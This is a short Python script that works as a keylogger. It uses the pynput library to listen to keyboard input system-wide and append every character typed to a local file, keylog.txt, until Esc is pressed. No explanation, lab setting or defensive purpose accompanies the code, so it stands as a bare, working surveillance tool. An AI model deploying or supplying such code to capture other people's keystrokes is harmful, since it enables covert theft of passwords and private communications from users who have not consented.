from pynput import keyboard

def on_press(key):
    try:
        with open("keylog.txt","a") as f:
            f.write(str(key.char))
    except AttributeError:
        if key == keyboard.Key.esc:
            return False
        pass

listener = keyboard.Listener(on_press = on_press)
listener.start()
listener.join()
